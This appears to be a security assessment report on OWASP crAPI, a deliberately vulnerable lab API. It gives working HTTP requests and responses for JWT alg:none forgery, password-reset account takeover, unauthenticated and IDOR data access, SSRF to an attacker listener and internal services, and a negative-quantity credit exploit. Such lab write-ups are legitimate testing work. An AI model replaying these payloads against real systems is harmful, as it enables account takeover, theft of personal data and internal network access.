# Security Assessment — crAPI at http://HOST_GW:9819

Target: `http://HOST_GW:9819` (OWASP crAPI — "completely ridiculous API")
Assessment type: External attacker able to self-register an account
Account used (attacker): `atk1797154723@example.com` / `Zz!123456` (userId 11)
Evidence directory: `/tmp/opencode/ev/` (raw request/response transcripts)

Services discovered (via gateway prefixes):
- `identity/`  — accounts, auth, vehicles, videos
- `workshop/`  — shop, orders, mechanic service requests/reports
- `community/` — forum (currently broken; see Appendix)

---

## FINDING 1 — JWT `alg:none` accepted + signature & expiry not validated (Critical)

The API trusts the JWT header `alg`. A token with `"alg":"none"` and an arbitrary
`sub`/`role` is accepted. In addition, the identity `/user/dashboard` endpoint
accepts a *tampered RS256 token whose signature was never recomputed*, and both
services accept **expired** tokens.

### 1a. alg:none impersonation of another user (admin)
Forged token (header `{"alg":"none","typ":"JWT"}`, payload `sub=admin@example.com`):

```
<JWT>
```

Request:
```
GET /identity/api/v2/user/dashboard HTTP/1.1
Authorization: Bearer <JWT>
```
Response:
```
HTTP/1.1 200 OK
{"id":5,"name":"Admin","email":"admin@example.com","number":"9010203040","picture_url":null,"video_url":"data:image/jpeg;base64,B7HoBfK09fDx0A==","video_name":"Admin_video","available_credit":100.0,"video_id":5,"role":"ROLE_ADMIN"}
```

Differential proof (same endpoint, same instant, two tokens):
- attacker's real token -> `{"id":11,"name":"Mallory","email":"atk1797154723@example.com",...}`
- forged alg:none token -> `{"id":5,"name":"Admin","email":"admin@example.com",...,"role":"ROLE_ADMIN"}`
Evidence: `ev/15_jwt_differential.txt`

The same alg:none token is accepted by the workshop service:
```
GET /workshop/api/shop/orders/all  -> {"orders":[{"id":5,"user":{"email":"admin@example.com",...}}]}
GET /identity/api/v2/vehicle/vehicles -> admin's vehicle 6NBBY70FWUM324316, uuid f5c506f5-...
```

### 1b. Tampered RS256 token (original signature kept) accepted
Payload changed `sub` to `admin@example.com`, signature untouched:
```
GET /identity/api/v2/user/dashboard
Authorization: Bearer <RS256 header>.<modified payload>.<original signature>
```
-> 200 OK, returns Admin's dashboard. Signature is not verified on this path.
Evidence: `ev/04_jwt_signature_bypass.txt`

### 1c. Expired tokens accepted
A forged alg:none token with `exp` one hour in the past still returns Admin's
dashboard, Admin's orders and Admin's vehicle from all three services.
Evidence: `ev/14_jwt_expired.txt`

Impact: Authentication bypass / privilege escalation. An unauthenticated attacker
can mint a token for any account (e.g. `admin@example.com`) and read that user's
profile, vehicles, orders and GPS location, or reset that user's password (Finding 2).

Public JWKS is also exposed at `GET /.well-known/jwks.json` (200, no auth) — minor, but
facilitates offline analysis of the RS256 key.

---

## FINDING 2 — Full account takeover: password reset needs no old password (Critical)

`POST /identity/api/v2/user/reset-password` only requires a bearer token and a new
password. No current password / step-up. Combined with Finding 1, an attacker can
change ANY user's password and then log in as them.

Request (forged alg:none token for `test@example.com`):
```
POST /identity/api/v2/user/reset-password
Authorization: Bearer <JWT>
Content-Type: application/json

{"password":"Taken!2345"}
```
Response:
```
HTTP/1.1 200 OK
{"message":"Password reset successful.","status":0}
```
Then log in as the victim with the new password:
```
POST /identity/api/auth/login
{"email":"test@example.com","password":"Taken!2345"}
-> 200 {"token":"<JWT>..","type":"Bearer","message":"Login successful","mfaRequired":false}
```
Evidence: `ev/ato_reset.json`, `ev/ato_login.json`

Note: the reset endpoint also accepts the new password with **no token at all in the
body** and no `old_password`; only the Authorization header is used.

---

## FINDING 3 — Unauthenticated order details incl. payment card metadata (Critical/High)

`GET /workshop/api/shop/orders/{id}` requires **no** Authorization header and returns
any order, including the buyer's email/phone and stored payment details.

Request (NO auth header, cache-buster to rule out a cache artifact):
```
GET /workshop/api/shop/orders/1?cb=...
```
Response:
```
HTTP/1.1 200 OK
{"order":{"id":1,"user":{"email":"adam007@example.com","number":"9876895423"},"product":{"id":1,"name":"Seat","price":"10.00","image_url":"images/seat.svg"},"quantity":2,"status":"delivered","transaction_id":"1dc9e464-50ae-4157-9771-8eaa60e837ce","created_on":"2026-12-13T09:34:22.429230"},"payment":{"transaction_id":"1dc9e464-50ae-4157-9771-8eaa60e837ce","order_id":1,"amount":20,"paid_on":"2026-12-13T09:34:22.429230","card_number":"XXXXXXXXXXXX9541","card_owner_name":"Adam","card_type":"Visa","card_expiry":"12/2027","currency":"USD"}}
```
Orders 1–8 all return `200` with no token (`orders/7`,`/8` are the attacker's own).
Evidence: `ev/06_order_no_auth.txt`

---

## FINDING 4 — Unauthenticated mechanic service-request / report access (High)

`GET /workshop/api/mechanic/service_request/{id}` requires no auth and leaks the
vehicle VIN, owner email/phone and free-text complaint.

Request (NO auth header):
```
GET /workshop/api/mechanic/service_request/1
```
Response:
```
HTTP/1.1 200 OK
{"id":1,"mechanic":{"id":1,"mechanic_code":"TRAC_JHN","user":{"email":"jhon@example.com","number":""}},"vehicle":{"id":3,"vin":"0NKPZ09IHOP508673","owner":{"email":"robot001@example.com","number":"9876570001"}},"problem_details":"My car BMW - 5 Series is having issues.\nCan you give me a call on my mobile 9876570001,\nOr send me an email at robot001@example.com\nThanks,\nRobot.\n","status":"inprogress",...}
```
Service requests 1–6 all return `200` with no token.
Evidence: `ev/07_service_request_no_auth.txt`

Related unauthenticated exposures (same family):
- `GET /workshop/api/merchant/service_requests/{VIN}` -> all reports for any VIN (200, no auth).
  e.g. `.../0NKPZ09IHOP508673` returns 4 requests with robot001@example.com / 9876570001.
  Evidence: `ev/08_merchant_service_requests_no_auth.txt`
- `GET /workshop/api/mechanic/download_report?filename=report_1` -> PDF report, 200, no auth
  (report_1..report_3 available). Evidence: `ev/09_download_report_no_auth.*`

---

## FINDING 5 — BOLA / IDOR on orders (High)

Authenticated, `GET /workshop/api/shop/orders/{id}` ignores object ownership.
Using the attacker token, orders belonging to other users are returned:

```
GET /workshop/api/shop/orders/1   (attacker bearer token)
-> {"order":{"id":1,"user":{"email":"adam007@example.com","number":"9876895423"},...},
    "payment":{"card_number":"XXXXXXXXXXXX9541","card_owner_name":"Adam","card_type":"Visa","card_expiry":"12/2027",...}}
GET /workshop/api/shop/orders/5 -> admin@example.com / card 3656 MasterCard 10/2029
```
Evidence: `ev/02_order_BOLA.txt`, `ev/order_1.json`, `ev/order_5.json`

---

## FINDING 6 — BOLA / IDOR on mechanic reports & service requests (High)

`GET /workshop/api/mechanic/mechanic_report?report_id=1` returns any user's report
(VIN, owner email/phone, complaint) regardless of ownership.
```
GET /workshop/api/mechanic/mechanic_report?report_id=1   (attacker bearer token)
-> {"id":1,"vehicle":{"id":3,"vin":"0NKPZ09IHOP508673","owner":{"email":"robot001@example.com","number":"9876570001"}},"problem_details":"My car BMW - 5 Series ...","status":"inprogress",...}
```
`GET /workshop/api/mechanic/service_request/{id}` is both unauthenticated (Finding 4)
and owner-agnostic.
Evidence: `ev/03_service_request_BOLA.txt`, `ev/service_request_1.json`

---

## FINDING 7 — BOLA on vehicle location (GPS) (High)

`GET /identity/api/v2/vehicle/{vehicleUuid}/location` does not check that the vehicle
belongs to the caller. Using the attacker's own token and Admin's vehicle UUID
(obtained via Finding 1) returns Admin's live location:
```
GET /identity/api/v2/vehicle/f5c506f5-3af2-4120-926c-64ad8b10ddc2/location
Authorization: Bearer <attacker token>
```
Response:
```
HTTP/1.1 200 OK
{"carId":"f5c506f5-3af2-4120-926c-64ad8b10ddc2","vehicleLocation":{"id":5,"latitude":"37.406769","longitude":"-94.705528"},"fullName":"Admin","email":"admin@example.com"}
```
Evidence: `ev/01_vehicle_location_BOLA.txt`, `ev/vehicle_location_bola.json`

---

## FINDING 8 — BFLA / BOLA write: normal user modifies anyone's service-request status (Medium/High)

The status-update endpoint (intended for mechanics) is callable by an ordinary user
and is not object-scoped. Attacker (ROLE_USER) changed service request 6 that belongs
to Admin's vehicle (id 5 / VIN 6NBBY70FWUM324316) from `pending` to `completed`:
```
PUT /workshop/api/mechanic/service_request/6
Authorization: Bearer <attacker token>
Content-Type: application/json

{"status":"completed"}
```
Response:
```
HTTP/1.1 200 OK
{"id":6,...,"vehicle":{"id":5,"vin":"6NBBY70FWUM324316","owner":{"email":"admin@example.com","number":"9010203040"}},...,"status":"completed",...,"updated_on":"13 December, 2026, 10:01:23",...}
```
Evidence: `ev/status_sr6.txt`

---

## FINDING 9 — SSRF via "contact mechanic" (High)

`POST /workshop/api/merchant/contact_mechanic` takes an attacker-controlled
`mechanic_api` URL and performs a server-side request to it. The response is reflected
back, and the caller's bearer token is forwarded to the target.

### 9a. Out-of-band confirmation to attacker host
```
POST /workshop/api/merchant/contact_mechanic
Authorization: Bearer <attacker token>
{"mechanic_code":"TRAC_JHN","problem_details":"ssrf probe","vin":"6NBBY70FWUM324316",
 "mechanic_api":"http://AGENT_VM:8899/ssrf","repeat_request_if_failed":false,"number_of_repeats":1}
```
Response:
```
HTTP/1.1 200 OK
{"response_from_mechanic_api":{"ok":true},"status":200}
```
Listener received:
```
GET /ssrf?mechanic_code=TRAC_JHN&problem_details=ssrf+probe&vin=6NBBY70FWUM324316&...
  from HOST_GW  User-Agent: python-requests/2.30.0
  Authorization: Bearer <JWT>.   (attacker token forwarded)
```
Evidence: `ev/contact_mechanic_ssrf.txt`, `ssrf_hits.log`

### 9b. Read internal-only service (response reflection)
Pointing `mechanic_api` at the internal workshop service on `127.0.0.1:8889` returns
Admin's report through the API:
```
"mechanic_api":"http://127.0.0.1:8889/workshop/api/mechanic/mechanic_report?report_id=3"
->
{"response_from_mechanic_api":{"id":3,...,"vehicle":{"vin":"6NBBY70FWUM324316","owner":{"email":"admin@example.com","number":"9010203040"}},"problem_details":"My car Audi - RS7 ...","status":"inprogress",...},"status":200}
```
Evidence: `ev/12_ssrf_internal.txt`

---

## FINDING 10 — Business logic: negative quantity inflates wallet credit (Medium)

`POST /workshop/api/shop/orders` accepts a negative `quantity`; the order is created
with a negative amount and the user's store credit is increased.
```
POST /workshop/api/shop/orders
Authorization: Bearer <attacker token>
{"product_id":1,"quantity":-1}
```
Response:
```
HTTP/1.1 200 OK
{"id":7,"message":"Order sent successfully.","credit":100.0}
```
Credit before: 90.0 -> after: 100.0. Order 7 detail:
```
{"order":{"id":7,...,"quantity":-1,...},"payment":{...,"amount":-10,...}}
```
Evidence: `ev/11_negative_qty.txt`

---

## FINDING 11 — User enumeration via forgot-password (Medium/Low)

`POST /identity/api/auth/forget-password` distinguishes registered from unregistered
emails:
- unregistered: `HTTP 404 {"message":"Given Email is not registered! nobody_xyz@example.com","status":404}`
- registered:   `HTTP 504` (server proceeds to send mail) for `test@example.com`

The error also echoes the supplied address.
Evidence: `ev/13a_userenum_nonexistent.txt`, `ev/13b_userenum_existing.txt`

---

## FINDING 12 — OTP verification has no lockout/rate-limit (Medium, supporting)

After triggering a password reset for `test@example.com`, six consecutive wrong OTPs
(0000,1234,1111,9999,2580,0001) were all answered
`{"message":"Invalid OTP! Please try again..","status":500}` with no lockout/backoff,
so the short numeric OTP can be brute-forced. `POST /identity/api/auth/v3/check-otp`
takes `{email,otp,password}`.

---

## FINDING 13 — Permissive CORS (Low/Info)

Authenticated responses return `Access-Control-Allow-Origin: *`
(no `Allow-Credentials`). Because auth is a bearer token rather than a cookie this is
low impact, but any web origin can read API responses if it obtains the token.
```
GET /identity/api/v2/user/dashboard  with  Origin: https://evil.example.com
-> Access-Control-Allow-Origin: *
```

---

## Appendix — Observations (not confirmed vulnerabilities)

- `POST /identity/api/v2/vehicle/add_vehicle` always returns
  `403 {"message":"Sorry, This Vehicle is already added.","status":403}` for every
  unique/valid VIN (17 chars) tested, for multiple accounts — a functional defect,
  not a security issue. (Add-vehicle was therefore not usable to create a vehicle.)
- The `community/` service returns `401` quickly without a token but **times out / 502**
  on any authenticated request, so the forum could not be assessed.
- `login-with-token` (`/identity/api/auth/v4.0/user/login-with-token`) is disabled with
  `403 "not available after API version 2.7"`.
- Pagination/`report_id`/order-id inputs are strictly validated (numeric); no SQL
  injection was reproducible in `report_id`, `orders/{id}`, `offset`, `filename`, or VIN.
- `return_order` is correctly ownership-checked (returning another user's order gives
  `"You are not allowed to access this resource!"`).
